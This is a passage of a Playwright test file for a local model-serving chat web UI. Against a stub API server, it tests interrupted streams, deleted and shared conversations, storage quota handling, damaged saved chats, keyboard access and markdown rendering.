// sushi-test: tier=hermetic needs=node,playwright
// The chat tab in a real headless browser against a scriptable stub of the API (a local http server, so a stream
// can be cut, delayed or sent in pieces): what a broken stream, a deleted or shared conversation, a full browser
// store or a damaged saved chat does to the user's text, plus the markdown the models write.
// Needs Playwright with a Chromium build (global or local install); skips without one.
const fs = require('node:fs');
const http = require('node:http');
const path = require('node:path');
const { execSync } = require('node:child_process');
const assert = require('node:assert/strict');

function loadPlaywright() {
  const roots = [undefined];
  try { roots.push(path.join(execSync('npm root -g', { stdio: ['ignore', 'pipe', 'ignore'] }).toString().trim(), 'playwright')); } catch {}
  for (const root of roots) {
    try { return require(root ?? 'playwright'); } catch {}
  }
  return null;
}

const { assembleWebuiBuffer } = require('./lib/webui_html.cjs');
const PAGE_HTML = assembleWebuiBuffer();
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+jRZkAAAAASUVORK5CYII=', 'base64');
const model = (o = {}) => ({ id: 'Chat-A', state: 'ready', loaded: true, capabilities: ['chat'], context_length: 8192, bytes_on_disk: 2 ** 30, input_modalities: ['text'], ...o });
const sse = (res, obj) => res.write(`data: ${JSON.stringify(obj)}\n\n`);
const delta = (res, content) => sse(res, { choices: [{ delta: { content } }] });
const finish = (res) => { sse(res, { choices: [{ delta: {}, finish_reason: 'stop' }] }); res.end('data: [DONE]\n\n'); };
const head = (res) => { res.writeHead(200, { 'content-type': 'text/event-stream' }); res.flushHeaders(); };
const replying = (text) => (req, res) => { head(res); delta(res, text); finish(res); };
const trickling = (count, gap = 100) => async (req, res) => {
  head(res);
  for (let i = 0; i < count && !res.destroyed; i++) { delta(res, `tok${i} `); await sleep(gap); }
  if (!res.destroyed) finish(res);
};

async function startStub({ models = [model()], chat = replying('hello'), tools = () => ({ edit_default: false }), settings = null, onUnload = null, onLoad = null, port = 0 } = {}) {
  const state = { models, chat, tools, settings, onUnload, onLoad, calls: [] };
  const server = http.createServer(async (req, res) => {
    const p = new URL(req.url, 'http://x').pathname;
    let body = ''; for await (const piece of req) body += piece;
    state.calls.push({ method: req.method, path: p, body });
    const json = (o, status = 200) => { res.writeHead(status, { 'content-type': 'application/json' }); res.end(JSON.stringify(o)); };
    if (req.method === 'GET' && /^\/(chat|dashboard|models|settings)?$/.test(p)) { res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }); return res.end(PAGE_HTML); }
    switch (p) {
      case '/v1/models': return json({ data: state.models });
      case '/props': return json({ settings: { version: '9.9.9', mtp: {}, prefix_cache: {} }, memory: { available_bytes: 5e9, total_bytes: 2 ** 37 }, batching: {} });
      case '/v1/tools': return json(await state.tools(JSON.parse(body || '{}')));
      case '/v1/chat/completions': return state.chat(req, res, JSON.parse(body || '{}'));
      case '/v1/load-model': if (state.onLoad) state.onLoad(JSON.parse(body || '{}')); return json({ ok: true });
      case '/v1/unload-model': if (state.onUnload) state.onUnload(JSON.parse(body || '{}')); return json({ ok: true });
      case '/v1/settings': return json(state.settings ?? { server: {}, models: state.models.map((m) => ({ id: m.id, state: m.state, settings: {}, loaded_with: m.loaded_with ?? null })) });
      case '/v1/prefix-cache': return json({ namespaces: [] });
      case '/metrics.json': return json({ counters: {}, gauges: {}, histograms: {}, sessions: [] });
      default: return json({}, 404);
    }
  });
  await new Promise((resolve) => server.listen(port, '127.0.0.1', resolve));
  state.port = server.address().port;
  state.url = `http://127.0.0.1:${state.port}`;
  state.close = () => { server.closeAllConnections?.(); return new Promise((resolve) => server.close(resolve)); };
  opened.push(state.close);
  state.posts = () => state.calls.filter((c) => c.path === '/v1/chat/completions');
  return state;
}

async function open(browser, stub, { viewport = { width: 1440, height: 900 }, storage = {}, scheme = 'dark', clock = false, context = null, ready = true } = {}) {
  const ctx = context ?? await browser.newContext({ viewport, colorScheme: scheme });
  opened.push(() => ctx.close());
  const page = await ctx.newPage();
  page.setDefaultTimeout(4000);
  const errors = [];
  page.on('pageerror', (error) => errors.push(error.message));
  page.on('dialog', (dialog) => dialog.dismiss());
  await page.addInitScript((seed) => {
    if (sessionStorage.getItem('__seeded')) return;
    sessionStorage.setItem('__seeded', '1');
    try { localStorage.setItem('sushi-ui-mode', 'advanced'); for (const [k, v] of Object.entries(seed)) localStorage.setItem(k, v); } catch {}
  }, storage);
  if (clock) await page.clock.install();
  await page.goto(`${stub.url}/chat`);
  if (ready) {
    await page.waitForSelector('#modelSelect option', { state: 'attached' });
    // The side panels open with a transition: a panel the page marks open is ready once it is shown, and a focus or a
    // text read on a control inside it before that lands on a hidden element.
    await page.waitForFunction(() => [['left-open', 'chatSidebar'], ['right-open', 'chatRightbar']].every(([open, id]) => !document.getElementById('chatPanel').classList.contains(open) || getComputedStyle(document.getElementById(id)).visibility === 'visible'));
  }
  return { page, context: ctx, errors };
}

const chatOf = (id, title, messages) => ({ id, title, updated: Date.now(), messages });
const seedChats = (...chats) => ({ 'sushi-chats': JSON.stringify(chats) });
const send = async (page, text) => { await page.fill('#promptInput', text); await page.keyboard.press('Enter'); };
const stored = (page) => page.evaluate(() => JSON.parse(localStorage.getItem('sushi-chats') || '[]'));
const titles = (page) => page.$$eval('.conv-item .c-title', (nodes) => nodes.map((n) => n.textContent));
// A control nested in another (a button in a role=button row) is unreachable or announced wrongly by a screen reader.
const nestedControls = (page, root) => page.evaluate((selector) => {
  const control = 'button, a[href], input, select, textarea, summary, [tabindex], [role=button], [role=option], [role=link], [role=menuitem]';
  return [...document.querySelectorAll(`${selector} :is(${control})`)].filter((node) => node.parentElement.closest(`${selector} :is(${control})`)).map((node) => node.outerHTML.slice(0, 60));
}, root);
const idle = (page) => page.waitForSelector('#sendButton:not([hidden])');

// Everything a test opens is closed after it, pass or fail, so a failure cannot leave a server holding the process.
const opened = [];
const tests = [];
const test = (name, fn) => tests.push([name, fn]);

test('the generation fields say what the model uses unset, and a model that cannot say keeps the bare word', async ({ browser }) => {
  const known = model({ id: 'Known', meta: { default_max_tokens: 256000, default_temperature: 1, default_top_p: 0.95, default_top_k: 20 } });
  const engine = model({ id: 'Engine', meta: { default_max_tokens: 32768, default_temperature: 0.6, default_top_p: 1, default_top_k: 0 } });
  const cold = model({ id: 'Cold', state: 'unloaded', loaded: false });
  const stub = await startStub({ models: [known, engine, cold] });
  const { page, errors } = await open(browser, stub);
  const placeholders = () => page.evaluate(() => ['optMaxTokens', 'optTemperature', 'optTopP', 'optTopK'].map((id) => document.getElementById(id).placeholder));
  await page.selectOption('#modelSelect', 'Known');
  assert.deepEqual(await placeholders(), ['Default (256,000)', 'Default (1.0)', 'Default (0.95)', 'Default (20)']);
  await page.selectOption('#modelSelect', 'Engine');
  assert.deepEqual(await placeholders(), ['Default (32,768)', 'Default (0.6)', 'Default (1.0)', 'Default (off)']);
  await page.selectOption('#modelSelect', 'Cold');
  assert.deepEqual(await placeholders(), ['Default', 'Default', 'Default', 'Default']);
  assert.equal(await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth), true);
  assert.deepEqual(errors, []);
});

// "Reply" as a speed, length or state word is retired; it stays only where it means the answer's text.
const RETIRED_REPLY = /\\brepl(?:y|ies)\\s+(?:speed|length|tok|done|[\\d-])|\\breplying\\b|\\blast reply\\b|(?:faster|slower|slowly)\\s+repl|repl(?:y|ies)\\s+(?:come\\s+)?(?:faster|more slowly)|\\bspeeds?\\s+(?:up\\s+)?repl|\\breply tokens\\b/i;

test('every plain-worded chat label keeps its engineering name in the tooltip', async ({ browser }) => {
  const stub = await startStub({ models: [model({ input_modalities: ['text', 'image'] })] });
  const { page, errors } = await open(browser, stub);
  await page.waitForSelector('.perf-row .k');
  const terms = await page.$$eval('#chatRightbar [data-tip], #chatRightbar ~ * [data-tip], .badge[data-tip], .perf-row .k, #chatRightbar summary', (ns) =>
    Object.fromEntries(ns.map((n) => [n.textContent.trim().replace(/\s+/g, ' '), n.dataset.term ?? ''])));
  const want = { 'First token': /TTFT/, Prompt: /prompt_tokens/, 'Prompt speed': /prefill/, 'Generation speed': /decode/, Generated: /output tokens|completion_tokens/, 'Last request': /^$/,
    'Prompt cache (SSD)': /prefix cache/, '8,192-token context': /ctx_size|context window/, 'sees images': /vision/, 'Thinking budget': /reasoning_budget_tokens/ };
  for (const [label, term] of Object.entries(want)) {
    const key = Object.keys(terms).find((k) => k === label || k.startsWith(label));
    assert.ok(key, `${label} is a tooltip anchor (${Object.keys(terms)})`);
    assert.match(terms[key], term, `${label} names its technical term`);
  }
  const words = await page.evaluate(() => [...document.querySelectorAll('body *:not(script):not(style)')].flatMap((n) => [...n.childNodes].filter((c) => c.nodeType === 3).map((c) => c.textContent)
    .concat(['tip', 'term'].map((k) => n.dataset[k]), n.getAttribute('aria-label'), n.title)).filter(Boolean).join('\n'));
  assert.doesNotMatch(words, /guess|conversation cache/i, 'no page says guess or Conversation cache');
  assert.doesNotMatch(words, RETIRED_REPLY, 'no speed, length or state says reply: thinking and answer are the same generated tokens');
  assert.deepEqual(errors, []);
});

test('a refused request shows the server reason and what to do next, not a bare status code', async ({ browser }) => {
  const cases = [[503, 'The requested model is not loaded: load it on the Models page, then retry.', /on the Models page/], [400, 'Not enough GPU memory for this request: with a 9-token prompt and max_tokens 100 it needs 636 MB, and 635 MB is available.\nmax_tokens 40 fits: lower max_tokens to 40 or less, shorten the prompt, or free memory (quit other apps or unload another model).', /lower max_tokens/], [500, 'boom', /server log/]];
  for (const [status, message, next] of cases) {
    const stub = await startStub({ chat: (req, res) => { res.writeHead(status, { 'content-type': 'application/json' }); res.end(JSON.stringify({ error: { message } })); } });
    const { page, context } = await open(browser, stub);
    await send(page, 'question');
    const text = await (await page.waitForSelector('.chat-error span')).textContent();
    assert.ok(text.includes(message), `${status}: keeps the server's reason`);
    assert.match(text, next, `${status}: says what to do next`);
    assert.doesNotMatch(text, new RegExp(`^${status}:`), `${status}: no bare status prefix`);
    await context.close(); await stub.close();
  }
});

test('a stream that breaks keeps the words already shown, saved as an interrupted reply with Retry', async ({ browser }) => {
  for (const mode of ['destroy', 'errorEvent', 'cleanClose']) {
    const stub = await startStub({
      chat: async (req, res) => {
        head(res);
        delta(res, 'A partial answer the user already read. '); await sleep(120);
        delta(res, 'And a little more.'); await sleep(120);
        if (mode === 'destroy') res.socket.destroy();
        else if (mode === 'errorEvent') { sse(res, { error: { message: 'Metal OOM' } }); res.end(); } else res.end();
      },
    });
    const { page, context } = await open(browser, stub);
    await send(page, 'question');
    await page.waitForSelector('.chat-error');
    await idle(page);
    const view = await page.evaluate(() => ({ shown: [...document.querySelectorAll('.msg.assistant .content')].map((n) => n.textContent).join('|'), retry: !!document.querySelector('.chat-error .btn') }));
    assert.match(view.shown, /A partial answer the user already read\. And a little more\./, `${mode}: the partial stays on screen`);
    assert.equal(view.retry, true, `${mode}: Retry is offered`);
    const saved = (await stored(page))[0].messages;
    assert.deepEqual(saved.map((m) => m.role), ['user', 'assistant'], `${mode}: the partial reply is saved`);
    assert.match(saved[1].content, /And a little more/, `${mode}: saved text`);
    assert.match(saved[1].meta, /interrupted/, `${mode}: marked as interrupted`);
    await context.close(); await stub.close();
  }
});

test('deleting the conversation whose reply is streaming leaves it deleted', async ({ browser }) => {
  const stub = await startStub({ chat: trickling(30) });
  const { page, context } = await open(browser, stub, { storage: seedChats(chatOf('a', 'Doomed', [{ role: 'user', content: 'hi' }, { role: 'assistant', content: 'yo' }])) });
  await page.click('.conv-item');
  await send(page, 'follow-up');
  await page.waitForSelector('#stopButton:not([hidden])');
  await page.waitForTimeout(300);
  await page.click('.conv-item.selected [aria-label="Delete conversation"]');
  await page.click('.conv-item.selected .btn.danger');
  await page.waitForTimeout(1200);
  assert.deepEqual(await titles(page), [], 'the row stays gone');
  assert.equal((await stored(page)).length, 0, 'and stays out of the saved list');
  await context.close(); await stub.close();
});

test('two tabs share conversations instead of overwriting each other', async ({ browser }) => {
  const stub = await startStub();
  const context = await browser.newContext();
  const a = (await open(browser, stub, { context })).page;
  const b = (await open(browser, stub, { context })).page;
  await send(a, 'question from tab A'); await a.waitForSelector('.msg.assistant .content'); await idle(a);
  await b.waitForFunction(() => document.querySelectorAll('.conv-item').length === 1);
  await send(b, 'question from tab B'); await b.waitForSelector('.msg.assistant .content'); await idle(b);
  await a.waitForFunction(() => document.querySelectorAll('.conv-item').length === 2);
  await a.reload(); await a.waitForSelector('#modelSelect option', { state: 'attached' });
  assert.deepEqual((await titles(a)).sort(), ['question from tab A', 'question from tab B']);
  await a.hover('.conv-item:has-text("tab A")'); await a.click('.conv-item:has-text("tab A") [aria-label="Delete conversation"]'); await a.click('.conv-item .btn.danger');
  await b.waitForFunction(() => document.querySelectorAll('.conv-item').length === 1);
  await b.click('#newChatButton'); await send(b, 'third'); await b.waitForSelector('.msg.assistant .content'); await idle(b);
  await b.reload(); await b.waitForSelector('#modelSelect option', { state: 'attached' });
  assert.deepEqual((await titles(b)).sort(), ['question from tab B', 'third'], 'a deleted conversation does not come back from the other tab');
  await context.close(); await stub.close();
});

test('a full browser store says so once and keeps the newest conversations', async ({ browser }) => {
  const stub = await startStub();
  const filler = 'x'.repeat(1500);
  const old = [1, 2, 3, 4, 5, 6].map((i) => chatOf(`old${i}`, `Old ${i}`, [{ role: 'user', content: filler }]));
  const { page, context } = await open(browser, stub, { storage: seedChats(...old) });
  await page.evaluate(() => {
    const original = Storage.prototype.setItem;
    Storage.prototype.setItem = function (key, value) {
      if (key === 'sushi-chats' && value.length > 4500) { const e = new Error('quota'); e.name = 'QuotaExceededError'; throw e; }
      return original.call(this, key, value);
    };
  });
  await send(page, 'important question'); await page.waitForSelector('.msg.assistant .content'); await idle(page);
  assert.equal(await page.$$eval('.toast.err', (n) => n.length), 1, 'one warning, not one per save');
  assert.match(await page.textContent('#toastHost'), /storage is full/i);
  await page.evaluate(() => { delete Storage.prototype.setItem; });
  await page.reload(); await page.waitForSelector('#modelSelect option', { state: 'attached' });
  assert.ok((await titles(page)).includes('important question'), 'the conversation just held survives a reload');
  await context.close(); await stub.close();
});

// A tiny quota stands in for a full store, so no multi-megabyte string is ever built: the open conversation is never
// the one a full store drops, and a conversation this tab could not save is not another tab's to drop.
test('a full store drops the oldest chats, never the open one, and another tab cannot drop a chat held only in memory', async ({ browser }) => {
  const stub = await startStub();
  const filler = 'x'.repeat(20);
  const many = Array.from({ length: 51 }, (_, i) => ({ ...chatOf(`c${i + 1}`, `Chat ${i + 1}`, [{ role: 'user', content: filler }]), updated: i + 1 }));
  const { page, context } = await open(browser, stub, { storage: seedChats(...many) });
  await page.evaluate(() => {
    const original = Storage.prototype.setItem;
    window.__setItem = original;
    window.__quota = 600;
    Storage.prototype.setItem = function (key, value) {
      if (key === 'sushi-chats' && value.length > window.__quota) { const e = new Error('quota'); e.name = 'QuotaExceededError'; throw e; }
      return original.call(this, key, value);
    };
  });
  // c1 is the oldest conversation and the one on screen: the store drops the others, never it.
  await page.evaluate(() => { openChat('c1'); saveChats(); });
  const kept = (await stored(page)).map((chat) => chat.id);
  assert.ok(kept.includes('c1'), `the open conversation is kept (${kept})`);
  assert.ok(!kept.includes('c2') && !kept.includes('c3'), `the oldest others are dropped first (${kept})`);
  assert.match(await page.textContent('#toastHost'), /storage is full/i, 'and the warning names the oldest as the ones dropped');
  // Tightened to room for a single conversation: the open one is kept even when every other one has to go.
  await page.evaluate(() => { window.__quota = 150; saveChats(); });
  assert.deepEqual((await stored(page)).map((chat) => chat.id), ['c1'], 'the open conversation alone is kept when nothing else fits');
  // A conversation this tab could not save lives only in memory: another tab's write must not drop it.
  await page.evaluate(() => {
    window.__quota = 0;
    const held = { id: 'memory-only', title: 'Held in memory', updated: Date.now(), messages: [{ role: 'user', content: 'only here' }] };
    chats = [held, ...chats];
    currentChat = held;
    saveChats();
    window.__setItem.call(localStorage, 'sushi-chats', JSON.stringify([{ id: 'other', title: 'From the other tab', updated: Date.now(), messages: [{ role: 'user', content: 'hi' }] }]));
    window.dispatchEvent(new StorageEvent('storage', { key: 'sushi-chats', storageArea: localStorage }));
  });
  const shown = await titles(page);
  assert.ok(shown.includes('Held in memory'), `the memory-only conversation survives (${shown})`);
  assert.ok(shown.includes('From the other tab'), 'and the other tab\'s conversation arrives');
  assert.deepEqual(await page.$$eval('.conv-item.selected .c-title', (nodes) => nodes.map((n) => n.textContent)), ['Held in memory'], 'the open conversation stays open');
  await context.close(); await stub.close();
});

// The dashboard's poll rules, driven through the page's own functions under node:vm: a poll asked for while one is in
// flight is not dropped, and a model-list change mid-poll retries at once instead of waiting out the minimum gap.
test('the dashboard keeps a poll asked for during a poll, and retries a model-list change at once', async () => {
  const vm = require('node:vm');
  const dash = PAGE_HTML.toString('utf8').match(/<script id="dashboardScript">([\s\S]*?)<\/script>/)[1];
  const pollStart = dash.indexOf('function restart(');
  const pollSlice = dash.slice(pollStart, dash.indexOf('const interval = () =>', pollStart));
  const poll = vm.createContext({
    MIN_GAP: 2000, paused: false, timer: null, inflight: false, repoll: false, propsAt: 0, lastPollAt: 0, tickCalls: 0,
    clearTimeout: () => {}, setTimeout: () => 1, tick: () => { poll.tickCalls += 1; },
  });
  vm.runInContext(`${pollSlice}\nthis.pollSoon = pollSoon;`, poll);
  // A poll in flight keeps its place: the request is polled for the moment it lands, not dropped.
  poll.inflight = true; poll.repoll = false; poll.lastPollAt = 0;
  poll.pollSoon();
  assert.equal(poll.tickCalls, 0, 'no second poll starts while one is in flight');
  assert.equal(poll.repoll, true, 'the poll asked for is remembered');
  poll.inflight = false; poll.repoll = false;
  poll.pollSoon();
  assert.equal(poll.tickCalls, 1, 'with nothing in flight the poll runs at once');

  const serverStart = dash.indexOf('async function pollServer(');
  const serverSlice = dash.slice(serverStart, dash.indexOf('// The strip reads the shared model list', serverStart));
  const calls = [];
  const server = vm.createContext({
    SERVER_EVERY: 15000, MIN_GAP: 2000, paused: false, polling: false, dashActive: true, document: { hidden: false },
    propsAt: 0, lastServerAt: 0, propsGen: 0, modelList: [{ id: 'm', state: 'ready' }], modelProps: new Map(),
    lastData: null, feedOffline: false, renderCompact: () => {}, renderCards: () => {}, renderServer: () => {},
    api: async (path) => { calls.push(path); return { ok: true, json: async () => ({ settings: {}, memory: {} }) }; },
  });
  vm.runInContext(`${serverSlice}\nthis.pollServer = pollServer;`, server);
  const first = server.pollServer();
  // A model-list change mid-poll (syncModels) bumps the generation and clears propsAt, then asks for a fresh read.
  server.propsGen += 1; server.propsAt = 0;
  await first;
  await Promise.resolve();
  assert.deepEqual(calls, ['/props?model=m', '/props?model=m'], 'the retry is not held back by the poll that just ran');
});

test('Send with no chat model listed keeps the typed prompt', async ({ browser }) => {
  const stub = await startStub({ models: [] });
  const { page, context } = await open(browser, stub, { ready: false });
  await page.waitForTimeout(500);
  await send(page, 'A long prompt I spent ten minutes writing');
  await page.waitForTimeout(200);
  assert.equal(await page.inputValue('#promptInput'), 'A long prompt I spent ten minutes writing');
  assert.equal(stub.posts().length, 0);
  await context.close(); await stub.close();
});

test('a damaged saved conversation does not stop the chat page', async ({ browser }) => {
  const stub = await startStub();
  const cases = {
    'null message': [{ id: 'a', messages: [null, { role: 'user', content: 'x' }] }],
    'content is a number': [{ id: 'a', messages: [{ role: 'user', content: 42 }, { role: 'assistant', content: { x: 1 } }] }],
    'tool_calls is not a list': [{ id: 'a', messages: [{ role: 'user', content: 'x' }, { role: 'assistant', content: 'y', tool_calls: 'oops' }] }],
    'a null tool call': [{ id: 'a', messages: [{ role: 'user', content: 'x' }, { role: 'assistant', content: 'y', tool_calls: [null] }] }],
    'title is an object': [{ id: 'a', title: { a: 1 }, messages: [{ role: 'user', content: 'x' }] }],
    'images is a string': [{ id: 'a', messages: [{ role: 'user', content: 'x', images: 'data:' }] }],
    'no id': [{ messages: [{ role: 'user', content: 'x' }] }],
  };
  for (const [name, value] of Object.entries(cases)) {
    const { page, context, errors } = await open(browser, stub, { storage: { 'sushi-chats': JSON.stringify(value) } });
    assert.equal(await page.evaluate(() => document.getElementById('modelSelect').options.length), 1, `${name}: models load`);
    await page.click('.conv-item');
    await send(page, 'hello'); await page.waitForFunction(() => /hello/.test(document.getElementById('chatMessages').textContent)); await idle(page);
    assert.deepEqual(errors, [], name);
    await context.close();
  }
  await stub.close();
});

test('a reloaded image turn is never sent as an empty message, and is not regenerated blind', async ({ browser }) => {
  const stub = await startStub({ models: [model({ input_modalities: ['text', 'image'], capabilities: ['chat', 'vision'] })] });
  const { page, context } = await open(browser, stub, { storage: seedChats(chatOf('a', '', [{ role: 'user', content: '', droppedImages: 1 }, { role: 'assistant', content: 'A cat.' }])) });
  await page.click('.conv-item');
  await page.click('[aria-label="Regenerate the reply"]');
  await page.waitForTimeout(300);
  assert.equal(stub.posts().length, 0, 'regenerating a reply to an image that is gone sends nothing');
  assert.match(await page.textContent('#toastHost'), /image/i);
  await send(page, 'and the colour?'); await page.waitForFunction(() => /hello/.test(document.getElementById('chatMessages').textContent)); await idle(page);
  const wire = JSON.parse(stub.posts()[0].body).messages;
  assert.ok(wire.every((m) => m.role !== 'user' || (typeof m.content === 'string' ? m.content.trim() : m.content.length)), 'no empty user message on the wire');
  await context.close(); await stub.close();
});

test('the keyboard reaches Rename and Delete on a conversation row', async ({ browser }) => {
  const stub = await startStub();
  const { page, context } = await open(browser, stub, { storage: seedChats(chatOf('a', 'First', [{ role: 'user', content: 'hi' }]), chatOf('b', 'Second', [{ role: 'user', content: 'yo' }])) });
  assert.deepEqual(await nestedControls(page, '#conversationList'), [], 'no control sits inside another');
  assert.deepEqual(await page.evaluate(() => [...document.querySelectorAll('#conversationList, #conversationList [role]')].map((n) => n.getAttribute('role'))), ['list', 'listitem', 'listitem'], 'rows are list items, the open control is a real button');
  assert.equal(await page.evaluate(() => document.querySelectorAll('#conversationList .conv-item > button.c-open').length), 2);
  await page.focus('.conv-item:nth-child(2) .c-open');
  await page.keyboard.press('Tab');
  assert.equal(await page.evaluate(() => document.activeElement.getAttribute('aria-label')), 'Rename conversation', 'Tab from a row reaches its Rename button');
  await page.keyboard.press('Shift+Tab');
  await page.keyboard.press('Tab'); await page.keyboard.press('Tab');
  assert.equal(await page.evaluate(() => document.activeElement.getAttribute('aria-label')), 'Delete conversation');
  await page.keyboard.press('Enter');
  assert.ok(await page.$('.conv-item .btn.danger'), 'Enter on Delete asks for confirmation instead of opening the chat');
  assert.equal(await page.evaluate(() => document.activeElement.textContent), 'Delete?', 'the confirmation takes the focus');
  await page.keyboard.press('Enter');
  assert.deepEqual(await titles(page), ['First'], 'Enter again deletes');
  await page.focus('.conv-item .c-open'); await page.keyboard.press('Tab'); await page.keyboard.press('Enter');
  await page.keyboard.type('Kept'); await page.keyboard.press('Enter');
  assert.deepEqual(await titles(page), ['Kept']);
  assert.equal(await page.evaluate(() => document.activeElement.matches('.conv-item .c-open')), true, 'a rename ends on its row, not on the chat it would open');
  await page.evaluate(() => { document.activeElement.blur(); });
  await page.focus('.conv-item:nth-child(1) .c-open');
  await page.keyboard.press('Space');
  assert.ok(await page.$('.conv-item.selected'), 'Space on a row opens it');
  await context.close(); await stub.close();
});

test('renaming a conversation: leaving the box saves, Escape cancels', async ({ browser }) => {
  const stub = await startStub();
  const { page, context } = await open(browser, stub, { storage: seedChats(chatOf('a', 'First', [{ role: 'user', content: 'hi' }])) });
  await page.hover('.conv-item'); await page.click('[aria-label="Rename conversation"]');
  await page.fill('.conv-item input', 'Renamed');
  await page.evaluate(() => document.activeElement.blur());
  await page.waitForTimeout(100);
  assert.deepEqual(await titles(page), ['Renamed']);
  assert.equal((await stored(page))[0].title, 'Renamed');
  await page.hover('.conv-item'); await page.click('[aria-label="Rename conversation"]');
  await page.fill('.conv-item input', 'Discarded'); await page.keyboard.press('Escape');
  await page.waitForTimeout(100);
  assert.deepEqual(await titles(page), ['Renamed']);
  await context.close(); await stub.close();
});

const CASES = [
  ['a space before the language', '``` python\nprint(1)\n```\n\nAfter', { blocks: [['python', 'print(1)']], paras: ['After'] }],
  ['an info string after the language', '```python title="a.py"\nprint(1)\n```\n\nAfter', { blocks: [['python', 'print(1)']], paras: ['After'] }],
  ['a four-backtick fence around a fence', '````markdown\n```js\nx\n```\n````\n\nAfter', { blocks: [['markdown', '```js\nx\n```']], paras: ['After'] }],
  ['a tilde fence', '~~~\ncode\n~~~\n\nAfter', { blocks: [['code', 'code']], paras: ['After'] }],
  ['a fence inside a list item', '1. step\n   ```sh\n   ls\n   ```\n2. next', { blocks: [['sh', 'ls']], items: 2 }],
  ['a link whose address has a parenthesis', 'See [Foo](https://en.wikipedia.org/wiki/Foo_(bar)) now', { links: [['https://en.wikipedia.org/wiki/Foo_(bar)', 'Foo']], paras: ['See Foo now'] }],
  ['a pipe inside a code span in a table', '| a | b |\n|---|---|\n| `x|y` | 2 |', { cells: ['a', 'b', 'x|y', '2'] }],
  ['an escaped star', 'a \\* b \\* c', { paras: ['a * b * c'], ems: 0 }],
  ['an unterminated fence', 'text\n```js\nconst a = 1;', { blocks: [['js', 'const a = 1;']] }],
  ['stars with spaces around them are arithmetic', '2 * 3 * 4 = 24 and x ** 2 ** y', { paras: ['2 * 3 * 4 = 24 and x ** 2 ** y'], ems: 0, strongs: 0 }],
  ['emphasis beside a spaced star', 'Costs 5 * 2, *really* cheap', { paras: ['Costs 5 * 2, really cheap'], ems: 1 }],
  ['a numbered list inside a numbered list', '1. one\n   1. a\n   2. b\n2. two', { items: 2, sub: ['OL', 2] }],
  ['a list three levels deep', '- a\n  - b\n    - c\n      - d\n- e', { items: 2, depth: 4 }],
  ['a numbered list keeps its first number below the top', '1. one\n   5. five\n   6. six\n2. two', { sub: ['OL', 2], subStart: 5 }],
  ['a bullet inside a numbered inside a bullet', '- a\n  1. b\n     - c\n  2. d', { depth: 3, items: 1 }],
  ['triple stars are emphasis around strong', 'plain ***both*** and **bold** and *it*', { strongs: 2, ems: 2, nestedStrong: 1 }],
  ['triple stars with spaces are text', '2 *** 3 *** 4', { paras: ['2 *** 3 *** 4'], strongs: 0, ems: 0 }],
  ['TeX in parentheses, brackets and dollars is shown as written', 'Inline \\( a^2+b^2=c^2 \\) and\n\n\\[ \\sum_{i=1}^n *x* \\]\n\n$$ \\frac{a}{b} $$', { paras: ['Inline \\( a^2+b^2=c^2 \\) and', '\\[ \\sum_{i=1}^n *x* \\]', '$$ \\frac{a}{b} $$'], ems: 0 }],
  ['a lone backslash-paren keeps its backslash', 'a \\( b', { paras: ['a \\( b'] }],
  ['strikethrough', 'a ~~gone~~ b and ~ alone ~', { paras: ['a gone b and ~ alone ~'], dels: ['gone'] }],
  ['task list items carry a checkbox', '- [x] done\n- [ ] todo\n- plain', { items: 3, checks: [true, false], paras: [] }],
  ['table alignment', '| a | b | c |\n|:---|---:|:---:|\n| 1 | 2 | 3 |', { aligns: ['left', 'right', 'center', 'left', 'right', 'center'] }],
  ['a bare address is a link and its sentence punctuation is not', 'See https://example.org/x_y?a=1, or (https://example.org/p_(q)). Done.', { links: [['https://example.org/x_y?a=1', 'https://example.org/x_y?a=1'], ['https://example.org/p_(q)', 'https://example.org/p_(q)']], paras: ['See https://example.org/x_y?a=1, or (https://example.org/p_(q)). Done.'] }],
  ['a bare address inside a code span stays code', 'run `curl https://example.org` now', { links: [] }],
  ['an address in a link label is not linked twice', '[site https://a.example](https://b.example)', { links: [['https://b.example/', 'site https://a.example']] }],
  ['a numbered list right after a bullet list is its own list', '- one\n- two\n1. first\n2. second', { topLists: ['UL', 'OL'] }],
  ['setext headings', 'Title\n=====\n\nSub\n---\n\ntext', { headings: [['H1', 'Title'], ['H2', 'Sub']], paras: ['text'] }],
  ['an underline under a two-line paragraph is not a heading', 'one\ntwo\n---\nthree', { paras: ['one\ntwo\n---\nthree'], headings: [] }],
  // Board-feed regressions (worker `board_post` tool-arg text): CRLF, literal escapes, code spans, underscore emphasis.
  ['CRLF heading and list survive worker tool-arg newlines', '# Status\r\n\r\n**Done:** ok\r\n- one\r\n- two', { headings: [['H1', 'Status']], paras: ['Done: ok'], items: 2 }],
  ['CR-only line endings normalize to lines', 'Line one\rLine two\r- item', { paras: ['Line one\nLine two'], items: 1 }],
  ['literal backslash-n escapes unescape when no real newlines', '**Status:** done\\n- fixed board.js\\n- tests pass', { paras: ['Status: done'], items: 2 }],
  ['literal escapes stay verbatim inside fencing and code spans', 'Run `echo hi\\nthere` now', { paras: ['Run echo hi\\nthere now'], ems: 0 }],
  ['a Windows path mentioning an escape stays literal', 'Open C:\\new\\notes.txt please', { paras: ['Open C:\\new\\notes.txt please'] }],
  ['multi-backtick code span keeps inner ticks', 'Use ``a ` b`` inline here.', { paras: ['Use a ` b inline here.'] }],
  ['multi-line code span renders as code', 'Use `some\ncode` span here.', { paras: ['Use some\ncode span here.'] }],
  ['underscore emphasis at word boundaries', 'This is _italic_ and __bold__ text.', { paras: ['This is italic and bold text.'], ems: 1, strongs: 1 }],
  ['snake_case identifiers stay literal', 'Call foo_bar_baz() and set MAX_DOM_MESSAGES = 500.', { paras: ['Call foo_bar_baz() and set MAX_DOM_MESSAGES = 500.'], ems: 0, strongs: 0 }],
];
test('the markdown the models write: fences, links, tables and escapes', async ({ browser }) => {
  const stub = await startStub();
  const { page, context } = await open(browser, stub);
  for (const [name, markdown, want] of CASES) {
    const got = await page.evaluate((md) => {
      const host = document.createElement('div');
      host.appendChild(renderMarkdown(md));
      return {
        blocks: [...host.querySelectorAll('.code-block')].map((b) => [b.querySelector('.cb-head span').textContent, b.querySelector('pre').textContent]),
        paras: [...host.querySelectorAll(':scope > p')].map((p) => p.textContent),
        items: host.querySelectorAll(':scope > ol > li, :scope > ul > li').length,
        links: [...host.querySelectorAll('a')].map((a) => [a.href, a.textContent]),
